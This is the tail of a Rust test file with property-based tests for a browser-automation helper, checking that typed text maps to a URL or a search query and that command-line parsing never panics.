        assert_eq!(key_event("a").unwrap()["windowsVirtualKeyCode"], 65);
        assert!(key_event("NotAKey").is_err());
    }
}

// Property tests (proptest).
#[cfg(test)]
mod props {
    use super::*;
    use proptest::prelude::*;

    proptest! {
        #[test]
        fn typed_text_is_a_url_or_a_search_or_nothing(typed in "\\PC{0,80}") {
            let out = address_for(&typed);
            prop_assert_eq!(out.is_none(), typed.trim().is_empty());
            if let Some(url) = out {
                prop_assert!(!url.is_empty() && !url.contains(' '), "{url:?}");
            }
        }

        #[test]
        fn plain_words_search_and_hosts_open(host in "[a-z]{3,10}\\.(com|org|dev)") {
            let url = address_for(&host).unwrap();
            prop_assert!(url.starts_with("https://") || url.starts_with("http://"));
            let search = address_for(&format!("{host} cats")).unwrap();
            prop_assert!(search.contains("cats"));
        }

        #[test]
        fn browser_command_lines_never_panic(
            words in prop::collection::vec("\\PC{0,12}", 0..6),
            first in prop::sample::select(vec!["open", "goto", "back", "eval", "click", "key", "zoom", "x"]),
        ) {
            let mut args = vec![first.to_string()];
            args.extend(words);
            let _ = build_call(&args, Some("1"), "C:/x");
        }
    }
}
